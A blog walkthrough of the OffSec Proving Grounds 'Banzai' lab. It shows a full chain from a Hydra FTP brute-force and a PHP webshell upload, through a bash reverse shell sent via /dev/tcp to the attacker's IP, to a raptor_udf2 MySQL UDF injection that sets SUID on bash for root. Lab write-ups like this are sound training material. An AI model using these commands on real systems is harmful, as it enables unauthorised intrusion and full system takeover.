---
layout: post
title: "Offsec Proving Grounds - Banzai Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-23
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, ftp-anon, hydra, php-webshell, mysql-udf, raptor-udf2, udf-injection, suid]
img: ":2025-12-23-banzai/Pasted-image-20251223142202.png"
image_viewer_on: true
image_lazy_loader_on: true
---

IP: 192.168.197.56
Kali: 192.168.45.191

## Overview

Banzai is an intermediate Linux machine on OffSec Proving Grounds that chains together four distinct weaknesses into a clean root compromise. The attack surface begins with a publicly facing FTP service running weak credentials, widens into remote code execution through a PHP webshell uploaded to the web root, and then escalates to root through a textbook MySQL **User Defined Function (UDF) injection** attack — one of the most instructive privilege escalation techniques available on Linux systems where MySQL is running as root. Each step in this chain is independently interesting, but together they demonstrate how a single misconfigured service can be the first domino in a full system compromise.

## Vulnerabilities

| Vulnerability | Service | Impact |
| --- | --- | --- |
| Weak FTP credentials (admin:admin) | FTP port 21 (vsFTPd 3.0.3) | Write access to web document root |
| PHP webshell upload via FTP | HTTP port 8295 (Apache) | RCE as www-data |
| MySQL root credentials in config.php | MySQL port 3306 | Database access as root |
| MySQL UDF injection (raptor_udf2) | MySQL 5.7.30 running as root | SUID bash → root shell |

## Findings

**Attack chain:**

1. Nmap/RustScan → ports 21 (FTP), 8295 (HTTP), 3306 (MySQL)
2. OSINT on staff page → username wordlist via username-anarchy
3. Hydra FTP brute-force → `admin:admin`
4. FTP root mapped to web document root on port 8295
5. PHP webshell uploaded to `contactform/` → RCE as `www-data`
6. `/var/www/config.php` → MySQL credentials `root:EscalateRaftHubris123`
7. MySQL 5.7.30 running as root + `raptor_udf2.c` pre-staged in `/var/www/`
8. Compiled shared library → loaded into MySQL plugin directory → `do_system` UDF created
9. `do_system('chmod +s /bin/bash')` → `bash -p` → root

---

## Recon

### Port Scan

| Port | Service | Version |
| --- | --- | --- |
| 21 | FTP | vsFTPd 3.0.3 |
| 8295 | HTTP | Apache (web root) |
| 3306 | MySQL | 5.7.30 |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Notice that the HTTP service is running on port **8295** rather than the standard port 80. Non-standard ports are worth noting because they often represent developer or staging services that administrators did not harden with the same care as the production-facing port 80. More importantly here, the combination of FTP and an HTTP server on the same box immediately raises a question: does the FTP root correspond to the web server's document root? If so, authenticated FTP access translates directly into the ability to drop executable files served by Apache.

Port 3306 being open externally is also a signal worth following. By default, MySQL binds to `127.0.0.1`. An externally accessible MySQL port means either the bind address was deliberately changed or a firewall rule was absent — either way, it broadens the attack surface considerably once credentials are obtained.

---

## Enumeration

### Web — Staff Page OSINT

The website hosted a staff directory page listing the following individuals:

| Name | Role |
| --- | --- |
| Walter White | CEO |
| Sarah Jhinson | Product Manager |
| William Anderson | CTO |
| Amanda Jepson | Accountant |

This is significant because real employee names on a company site give an attacker a principled starting point for username generation. Rather than attacking FTP with a generic wordlist, we can generate a targeted list of likely username formats — first initial + last name, full first name, and so on — which dramatically reduces the keyspace.

```bash
# Save names to file, one per line
username-anarchy -i names.txt > users.txt
```

`username-anarchy` applies common corporate username formats to each name and outputs all permutations. The resulting wordlist is small enough that even a low-thread brute-force runs quickly.

### FTP Brute-Force — Hydra

```bash
hydra -L users.txt \
  -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/best110.txt \
  ftp://192.168.197.56 -t 4
```

The `-t 4` flag limits Hydra to four concurrent threads. FTP servers like vsFTPd will ban source IPs that generate too many failed authentication attempts in rapid succession, so throttling is prudent. The `best110.txt` list from SecLists covers the most common passwords and is effective precisely because weak credentials like `admin:admin` appear near the top.

Result: `admin:admin`

### FTP — Document Root Confirmation

```bash
ftp 192.168.197.56
# user: admin, pass: admin
ftp> ls
```

The FTP directory listing revealed:

```text
index.php
contactform/
css/
img/
js/
lib/
```

This is the web application's document root. The structure maps one-to-one with what a browser would see at `http://192.168.197.56:8295/`. What this tells us is that any file we write over FTP becomes immediately accessible via HTTP — including PHP files, which Apache will execute rather than serve as plain text.

---

## Users & Credentials

| User | Password | Source |
| --- | --- | --- |
| admin | `admin` | Hydra FTP brute-force |
| root (MySQL) | `EscalateRaftHubris123` | /var/www/config.php |

---

## Initial Foothold

### PHP Webshell Upload via FTP

The simplest and most reliable webshell for initial access is a one-liner that passes a URL parameter directly to `system()`. It has no dependencies, no moving parts, and is trivially testable with `curl`.

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

The shell is placed in the `contactform/` subdirectory rather than the document root itself. This is a minor operational detail: placing a webshell in a less-visited subdirectory reduces the chance of incidental discovery by other users of a shared lab environment, and mirrors real-world tradecraft where persistence artifacts are planted away from obvious paths.

```bash
ftp 192.168.197.56
# user: admin, pass: admin
ftp> cd contactform
ftp> put shell.php
```

Confirm remote code execution:

```bash
curl http://192.168.197.56:8295/contactform/shell.php?cmd=id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The response `uid=33(www-data)` confirms the web server process executed our command. At this point we have unauthenticated RCE as the Apache service account.

### Reverse Shell

A URL-encoded bash reverse shell gives us an interactive PTY-capable session rather than the blind, non-interactive access provided by a webshell parameter:

```bash
curl "http://192.168.197.56:8295/contactform/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.45.191/8080+0>%261'"
```

With a listener running on port 8080, this spawns an interactive reverse shell as `www-data`. The `%26` is URL-encoded `&` and `%261` is URL-encoded `&1`, necessary because the shell metacharacters `>&` and `0>&1` would be interpreted by the shell processing the curl command before they reach the server if passed unencoded.

---

## Privilege Escalation

### MySQL UDF Injection (raptor_udf2)

#### Finding MySQL Credentials

Web applications frequently store database credentials in configuration files that the application user (`www-data`) can read but that are not visible to an unauthenticated attacker. A logical first step after landing a shell is to look for these:

```bash
cat /var/www/config.php
```

```php
define('DBUSER', 'root');
define('DBPASS', 'EscalateRaftHubris123');
```

A common misconception here is that finding database credentials only matters if you want to dump the database schema. In this context, the credentials are interesting for a different reason entirely: **MySQL 5.7.30 is running as the root OS user**, which means any command MySQL can execute runs with root privileges on the underlying system.

Confirm this from the shell:

```bash
ps aux | grep mysql
# root  ... /usr/sbin/mysqld
```

#### Understanding MySQL UDF Injection

**User Defined Functions (UDFs)** are a MySQL extension mechanism that allows developers to write custom functions in C or C++, compile them as shared libraries (`.so` on Linux, `.dll` on Windows), and load them into MySQL at runtime. Once loaded, a UDF is callable from SQL like any built-in function.

The attack primitive here is: if we can load a UDF that calls `system()` from C, and if MySQL is running as root, then calling that UDF from SQL is equivalent to running an OS command as root. This technique was first publicly documented and weaponized by Marco Ivaldi (`@0xdead-beefhax`) in the `raptor_udf2` project, which has been a standard part of post-exploitation tooling against misconfigured MySQL installations for over a decade.

The prerequisite conditions for this attack are:

1. MySQL is running as a privileged OS user (root in this case)
2. You have MySQL access with `FILE` privilege (available to the `root` MySQL user by default)
3. MySQL's `plugin_dir` is writable or reachable via `INTO DUMPFILE`

#### Compiling the Shared Library

The source file `raptor_udf2.c` was pre-staged at `/var/www/` on this target — a deliberate hint from the lab designers. In a real engagement you would transfer it from your Kali machine via the existing www-data shell.

```bash
# Compile the object file with debug symbols
gcc -g -c raptor_udf2.c

# Link as a shared library with SONAME metadata
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```

The `-shared` flag produces a shared object rather than an executable. The `-Wl,-soname,raptor_udf2.so` instructs the linker to embed the library's name in its own metadata, which MySQL uses when registering the UDF. The `-lc` links against the standard C library, which provides the `system()` call that `raptor_udf2` wraps.

#### Loading the UDF into MySQL

Connect to MySQL using the root credentials found in `config.php`:

```bash
mysql -u root -p'EscalateRaftHubris123'
```

The technique for getting the binary `.so` file into MySQL's plugin directory uses MySQL's `LOAD_FILE()` and `INTO DUMPFILE` primitives. `LOAD_FILE()` reads an arbitrary file from the filesystem into a MySQL BLOB value. `INTO DUMPFILE` writes a query result to a file — critically, it writes raw bytes without any escaping, which is exactly what a binary shared library requires.

```sql
use mysql;

-- Stage the .so as a BLOB in a temporary table
create table foo(line blob);
insert into foo values(load_file('/var/www/raptor_udf2.so'));

-- Write the raw binary to MySQL's plugin directory
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';

-- Register the do_system function from the shared library
create function do_system returns integer soname 'raptor_udf2.so';
```

Notice how `INTO DUMPFILE` is doing the heavy lifting: it allows MySQL (running as root) to write an arbitrary file to an arbitrary path that root can reach — including the plugin directory. Standard `OUTFILE` would corrupt binary files with escape sequences; `DUMPFILE` does not.

#### Escalating to Root

With `do_system` registered as a SQL function, any SQL statement that calls it will execute its argument as a shell command under the MySQL process's OS identity — which is root.

```sql
select do_system('chmod +s /bin/bash');
```

The `chmod +s` sets the **SUID** (Set User ID) bit on `/bin/bash`. When a binary has the SUID bit set and is owned by root, any user who executes it receives a process running with the binary owner's effective UID — in this case, root. This is what makes the SUID bit on a system binary such a powerful privilege escalation primitive.

Exit MySQL and invoke the SUID bash:

```bash
bash -p
# -p preserves the effective UID rather than dropping to the real UID
whoami
# root
```

The `-p` flag is critical. By default, bash detects when its real UID differs from its effective UID (a security measure introduced to prevent privilege escalation through interactive bash) and drops privileges. The `-p` flag overrides this behavior and runs with the effective root UID set by the SUID bit.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

---

## What I Learned

**The FTP-to-web-root relationship is a classic misconfiguration.** It is not enough to restrict FTP access with credentials if those credentials are weak and if the FTP root overlaps with a web-executable directory. The two services should be isolated with different roots, and FTP should ideally be replaced entirely by SFTP.

**OSINT on staff pages is a force multiplier for credential attacks.** Using `username-anarchy` to generate a targeted wordlist from real employee names is orders of magnitude more effective than a blind attack against a full username wordlist. This is a technique worth internalizing: any time a web application surfaces real names, treat it as an enumeration artifact.

**MySQL running as root is rare in modern environments but still encountered in legacy deployments.** The UDF injection technique is a perfect illustration of privilege boundary violations — the database tier should never run with OS root privileges because any SQL-level code execution (via injection or authenticated access) becomes OS code execution at the highest privilege level.

**raptor_udf2 is not a novel exploit — it is a consequence of a configuration mistake.** The `.so` compiled and loaded without issue because all the prerequisites were met: MySQL had root OS privileges, the MySQL root account had `FILE` privilege, and the plugin directory was writable by the MySQL process. Removing any one of those conditions breaks the attack chain.

---

## References

- [raptor_udf2 — MySQL UDF exploitation, Marco Ivaldi](https://github.com/1N3/PrivEsc/blob/master/mysql/raptor_udf2.c)
- [MySQL UDF Exploitation — 0xdf hacks stuff](https://0xdf.gitlab.io)
- [CWE-250: Execution with Unnecessary Privileges](https://cwe.mitre.org/data/definitions/250.html)
- [GTFOBins — bash SUID](https://gtfobins.github.io/gtfobins/bash/#suid)
- [username-anarchy — urbanadventurer](https://github.com/urbanadventurer/username-anarchy)
- [SecLists — danielmiessler](https://github.com/danielmiessler/SecLists)
- [Hydra — THC](https://github.com/vanhauser-thc/thc-hydra)
- [vsFTPd 3.0.3 — documentation](https://security.appspot.com/vsftpd.html)
